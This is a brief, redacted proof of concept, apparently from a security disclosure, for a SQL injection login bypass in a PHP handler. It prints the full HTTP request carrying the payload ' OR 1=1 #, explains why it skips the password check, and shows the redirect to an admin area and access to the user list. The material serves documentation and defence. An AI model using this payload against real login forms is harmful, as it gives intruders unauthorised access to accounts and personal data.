# Redacted HTTP proof of concept

The documented request has this structure:

```http
POST /periksa_login.php HTTP/1.1
Host: example.invalid
Content-Type: application/x-www-form-urlencoded
Connection: close

username=%27+OR+1%3D1+%23&password=example
```

The username decodes to `' OR 1=1 #`. The `#` comments out the remaining password condition in the vulnerable SQL string. The documented response had this structure:

```http
HTTP/1.1 302 Found
Set-Cookie: PHPSESSID=[REDACTED]; path=/; secure
Location: admin/
```

The handler creates a session from the first returned account and redirects according to that account's role. The documented session provided access to the protected user list.

